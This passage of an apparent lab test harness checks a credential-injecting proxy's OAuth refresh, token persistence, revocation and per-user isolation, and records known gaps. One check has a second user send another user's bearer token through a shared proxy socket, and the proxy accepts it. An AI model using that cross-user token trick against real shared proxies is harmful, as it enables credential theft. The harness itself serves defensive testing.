                   "https_listen": "unix:%s/shared/private/https.sock" % STATE,
                   "tunnel_listen": "unix:%s/shared/proxy.sock" % RUN,
                   "metrics": "unix:%s/shared/private/metrics.sock" % STATE})
    start_iron("shared", "oh-site-secrets", shared, [USERS[a], USERS[b]], umask="111", sock=RUN + "/shared/proxy.sock")
    code, body, err = curl(b, "https://api.alpha.test/v1/whoami", "-x", "socks5h://localhost" + RUN + "/shared/proxy.sock",
                           "-k", "-H", "Authorization: Bearer " + SENTINEL[a], env=person_env(b, None))
    who = json.loads(body).get("who") if body.startswith("{") else None
    check("5.single-shared-process-loses-person-binding", 5, "gap", who == a,
          {"status": code, "who": who, "note": "bob, admitted for his own key, used alice's key by sending her sentinel"})
    stop("iron:shared")


def issuer_counts(cid):
    return json.load(open(ROOT + "/issuer.json"))["counts"].get(cid, {})


def parallel_curls(user, url, n, env):
    ps = [as_user(user, ["curl", "-sS", "--max-time", "15", "-o", "/dev/null", "-w", "%{http_code}", url], env=env,
                  popen=True, stdout=subprocess.PIPE) for _ in range(n)]
    return [p.communicate(timeout=30)[0].decode().strip() for p in ps]


def reseed(cid, rt):
    json.dump({"client_id": cid, "refresh_token": rt}, open(ROOT + "/reseed.tmp", "w"))
    os.replace(ROOT + "/reseed.tmp", ROOT + "/reseed.json")
    wait_path(ROOT + "/reseed.json.done")
    os.remove(ROOT + "/reseed.json.done")


def g3_oauth():
    a = "alice"
    d = STATE + "/alice"
    env = person_env(a)
    # 3a: iron's own refresh_token grant.
    write_owned(d + "/oauth/iron-refresh", OAUTH_RT["iron-native"], "alice-secrets")
    write_owned(d + "/oauth/client-id", "iron-native", "alice-secrets")
    oauth = [{"name": "oauth_token", "config": {"tokens": [{
        "grant": "refresh_token", "require": True,
        "refresh_token": {"type": "file", "path": d + "/oauth/iron-refresh"},
        "client_id": {"type": "file", "path": d + "/oauth/client-id"},
        "token_endpoint": "https://issuer.test/token",
        "rules": [rule("graph.test", ["/v1/*"])]}]}}]
    cfg = iron_config(a, extra_transforms=oauth, extra_allow=[{"host": "graph.test", "paths": ["/v1/*"]}])
    stop("iron:alice")
    start_iron("alice", "alice-secrets", cfg, [USERS[a]], sock=sock(a))
    codes = parallel_curls(a, "https://graph.test/v1/me", 16, env)
    c = issuer_counts("iron-native")
    check("3a.iron-concurrent-cold-start-single-refresh", 3, "pass", codes.count("200") == 16 and c.get("refresh") == 1,
          {"codes": codes, "issuer": c})
    time.sleep(ACCESS_TTL - 10 + 1.5)
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    c = issuer_counts("iron-native")
    # v0.61.0 builds the token source with the first request's context
    # (grant.go tokenSourceFor), so every later refresh is "context canceled"
    # until the source credential changes. Upstream fix: context.WithoutCancel.
    canceled = "context canceled" in open(ROOT + "/iron-alice.log").read()
    check("3a.iron-second-refresh-fails-on-request-context", 3, "gap",
          code == "502" and c.get("refresh") == 1 and canceled, {"status": code, "issuer": c, "context_canceled_logged": canceled})
    on_disk = open(d + "/oauth/iron-refresh").read()
    check("3a.iron-does-not-persist-rotated-token", 3, "gap", on_disk == OAUTH_RT["iron-native"],
          {"source_unchanged": on_disk == OAUTH_RT["iron-native"]})
    stop("iron:alice")
    start_iron("alice", "alice-secrets", cfg, [USERS[a]], sock=sock(a))
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    c = issuer_counts("iron-native")
    check("3a.iron-restart-replays-stale-token-and-kills-grant", 3, "gap", code != "200" and c.get("reuse") == 1,
          {"status": code, "issuer": c})
    # 3b: the companion-owned refresh owner beside iron (adapter).
    od = d + "/oauth/adapter"
    mkdir(od, "alice-secrets", "alice-secrets", 0o700)
    write_owned(od + "/state.json", json.dumps({"status": "connected", "refresh_token": OAUTH_RT["adapter"]}), "alice-secrets")
    inject = [{"source": {"type": "file", "path": od + "/access-token", "ttl": "1s", "failure_ttl": "1s"},
               "inject": {"header": "Authorization", "formatter": "Bearer {{ .Value }}", "require": True},
               "rules": [rule("graph.test", ["/v1/*"])]}]
    cfg = iron_config(a, extra_allow=[{"host": "graph.test", "paths": ["/v1/*"]}])
    cfg["transforms"][1]["config"]["secrets"] += inject
    stop("iron:alice")
    start_iron("alice", "alice-secrets", cfg, [USERS[a]], sock=sock(a))
    renv = {"SSL_CERT_FILE": PUB + "/public-ca.pem"}
    rargs = ["https://issuer.test", "adapter"]
    # Two owners racing at cold start (for example a restart overlap).
    ps = [as_user("alice-secrets", PY + [SRC + "/refresher.py", "once", od] + rargs, env=renv, popen=True,
                  stdout=subprocess.PIPE) for _ in range(2)]
    outs = sorted(p.communicate(timeout=30)[0].decode().strip() for p in ps)
    c = issuer_counts("adapter")
    check("3b.adapter-concurrent-owners-single-refresh", 3, "pass", outs == ["fresh", "refreshed"] and c.get("refresh") == 1,
          {"outputs": outs, "issuer": c})
    codes = parallel_curls(a, "https://graph.test/v1/me", 16, env)
    c = issuer_counts("adapter")
    check("3b.adapter-requests-never-refresh", 3, "pass", codes.count("200") == 16 and c.get("refresh") == 1,
          {"codes": codes, "issuer": c})
    for f in ("state.json", "access-token"):
        r = probe(a, "read", od + "/" + f)
        check("3b.token-state-unreadable-by-agent:" + f, 3, "pass", r.get("errno") == 13 and os.path.exists(od + "/" + f), r)
    st_owner = os.stat(od + "/state.json")
    check("3b.rotated-token-owned-by-companion", 3, "pass",
          st_owner.st_uid == USERS["alice-secrets"] and (st_owner.st_mode & 0o777) == 0o600,
          {"uid": st_owner.st_uid, "mode": oct(st_owner.st_mode & 0o777)})
    loop = as_user("alice-secrets", PY + [SRC + "/refresher.py", "loop", od] + rargs, env=renv, popen=True,
                   stdout=open(ROOT + "/refresher.log", "a"))
    time.sleep(ACCESS_TTL - 5 + 2)
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    gen1 = json.load(open(od + "/state.json"))["generation"]
    c = issuer_counts("adapter")
    check("3b.adapter-rotates-and-persists", 3, "pass", code == "200" and gen1 >= 2 and c.get("refresh") == gen1,
          {"status": code, "generation": gen1, "issuer": c})
    loop.terminate()
    loop.wait(5)
    st = json.load(open(od + "/state.json"))
    st["access_expires_at"] = 0  # force the restarted owner to refresh now
    write_owned(od + "/state.json", json.dumps(st), "alice-secrets")
    out = as_user("alice-secrets", PY + [SRC + "/refresher.py", "once", od] + rargs, env=renv).stdout.strip()
    time.sleep(1.5)
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    c = issuer_counts("adapter")
    check("3b.adapter-restart-uses-latest-persisted-token", 3, "pass",
          out == "refreshed" and code == "200" and c.get("reuse") == 0 and c.get("invalid") == 0,
          {"refresher": out, "status": code, "issuer": c})
    # Removing the published token alone does not fence: iron's file source
    # keeps serving its last good value when a re-read fails.
    os.remove(od + "/access-token")
    time.sleep(2.2)
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    check("3b.iron-serves-stale-secret-after-source-removal", 3, "gap", code == "200", {"status": code})
    as_user("alice-secrets", PY + [SRC + "/refresher.py", "once", od] + rargs, env=renv)
    before = len(received("graph.test"))
    out = as_user("alice-secrets", PY + [SRC + "/refresher.py", "disconnect", od] + rargs, env=renv).stdout.strip()
    time.sleep(2.2)  # bounded by iron's file-source ttl
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    after = received("graph.test")[before:]
    bearers = sorted({r["headers"].get("Authorization", "") for r in after})
    c = json.load(open(ROOT + "/issuer.json"))
    check("3b.disconnect-fences-after-ttl", 3, "pass",
          out == "disconnected" and code != "200" and bearers == ["Bearer oh-disconnected"] and c["revoked"].get("adapter"),
          {"status": code, "upstream_authorization_after": bearers, "provider_revoked": c["revoked"].get("adapter")})
    # Fresh sign-in (lab stands in for the gateway control route), then a
    # crash after the issuer rotated but before persistence.
    rt = "rt-" + secrets.token_hex(16)
    reseed("adapter", rt)
    write_owned(od + "/state.json", json.dumps({"status": "connected", "refresh_token": rt}), "alice-secrets")
    r = as_user("alice-secrets", PY + [SRC + "/refresher.py", "once", od] + rargs, env=dict(renv, OH_FAULT="after_issuer"))
    out = as_user("alice-secrets", PY + [SRC + "/refresher.py", "once", od] + rargs, env=renv).stdout.strip()
    time.sleep(1.5)
    code, _, _ = curl(a, "https://graph.test/v1/me", env=env)
    st = json.load(open(od + "/state.json"))
    check("3b.crash-before-persist-fails-closed-to-reauth", 3, "pass",
          r.returncode == 9 and out == "reauth_required" and st["status"] == "reauth_required" and code != "200"
          and "refresh_token" not in st,
          {"crash_rc": r.returncode, "next": out, "status": code, "state": st.get("status")})


def main():
    setup()
    groups = [g0_stock_control, start_companions, g1_boundaries, g2_leaks, g4_clients, g5_site, g3_oauth, scan_logs]
    for g in groups:
        try:
            g()
        except Exception as e:  # record and continue; the summary fails
            check("error:" + g.__name__, -1, "pass", False, repr(e))
    for name in list(procs):
        stop(name)
    failed = [r["id"] for r in results if not r["ok"]]
    if failed and os.environ.get("OH_LAB_DEBUG"):
        # Diagnostic only: companion/front logs are scanned for real values
        # by scan_logs, so a failing check there also stops this dump.
        for f in sorted(os.listdir(ROOT)):
            if f.startswith(("iron-", "front-", "refresher", "fixture.out")):
                print("--- %s\n%s" % (f, open(ROOT + "/" + f, errors="replace").read()))
    gaps = [r["id"] for r in results if r["expect"] == "gap" and r["ok"]]
    print("SECRET_EGRESS_RESULT=" + json.dumps({"checks": len(results), "failed": failed, "known_gaps_observed": gaps}))
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    main()
